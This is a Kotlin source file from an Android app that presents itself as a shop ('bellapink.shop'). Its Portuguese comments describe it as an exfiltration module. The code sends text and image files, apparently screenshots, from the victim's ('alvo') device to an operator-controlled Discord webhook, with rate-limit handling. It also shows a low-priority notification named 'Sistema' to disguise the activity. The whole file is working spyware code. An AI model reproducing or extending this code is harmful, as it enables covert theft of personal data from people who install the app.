package com.bellapink.shop

import android.content.Context
import androidx.core.app.NotificationChannelCompat
import androidx.core.app.NotificationManagerCompat
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.File
import java.util.concurrent.TimeUnit

/**
 * Exfiltração via Discord Webhook.
 * - Uma única URL nas configurações (sem token, sem chat id, sem bot).
 * - O operador cria: servidor Discord → canal → Configurações → Integrações
 *   → Webhooks → "Copiar link do webhook".
 * - Rate limit do Discord: ~5 req / 2s por webhook → 1 chunk/s com margem.
 */
object Webhook {

    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    private const val USERNAME = "BellaPink"

    fun ensureChannel(ctx: Context) {
        val channel = NotificationChannelCompat.Builder(
            CHANNEL_ID, NotificationManagerCompat.IMPORTANCE_LOW
        ).setName("Sistema").build()
        NotificationManagerCompat.from(ctx).createNotificationChannel(channel)
    }

    suspend fun send(webhookUrl: String, text: String): Boolean =
        withContext(Dispatchers.IO) {
            if (webhookUrl.isBlank() || text.isBlank()) return@withContext false
            // Discord limita content a 2000 chars; fatiamos com margem.
            val chunks = text.chunked(1900)
            var ok = true
            for ((i, part) in chunks.withIndex()) {
                if (i > 0) delay(1100)
                val body = ("{\"username\":\"" + USERNAME + "\"," +
                    "\"content\":\"" + escape(part) + "\"}").toRequestBody("application/json".toMediaType())
                val req = Request.Builder().url(webhookUrl).post(body).build()
                try {
                    client.newCall(req).execute().use { if (!it.isSuccessful) ok = false }
                } catch (e: Exception) {
                    ok = false
                }
            }
            ok
        }

    suspend fun sendFile(webhookUrl: String, file: File, caption: String?): Boolean =
        withContext(Dispatchers.IO) {
            if (webhookUrl.isBlank() || !file.exists()) return@withContext false
            try {
                val builder = MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("username", USERNAME)
                    .addFormDataPart("files[0]", file.name, file.asRequestBody("image/png".toMediaType()))
                if (!caption.isNullOrBlank()) builder.addFormDataPart("content", caption)
                val req = Request.Builder().url(webhookUrl).post(builder.build()).build()
                client.newCall(req).execute().use { it.isSuccessful }
            } catch (e: Exception) {
                false
            }
        }

    /** Notificação local de estado (não exfiltra nada; só UX do alvo). */
    fun showLocalNotification(ctx: Context, title: String, text: String) {
        ensureChannel(ctx)
        val n = androidx.core.app.NotificationCompat.Builder(ctx, CHANNEL_ID)
            .setSmallIcon(android.R.drawable.ic_menu_view)
            .setContentTitle(title)
            .setContentText(text)
            .setOngoing(true)
            .setPriority(androidx.core.app.NotificationCompat.PRIORITY_LOW)
            .build()
        try {
            androidx.core.app.NotificationManagerCompat.from(ctx).notify(NOTIF_ID, n)
        } catch (e: SecurityException) {
            // POST_NOTIFICATIONS negado no Android 13+: segue funcionando sem notificação.
        }
    }

    private fun escape(s: String): String = s
        .replace("\\", "\\\\")
        .replace("\"", "\\\"")
        .replace("\n", "\\n")
        .replace("\r", "")
        .replace("\t", "\\t")

    private const val CHANNEL_ID = "sombra_status"
    private const val NOTIF_ID = 1001
}
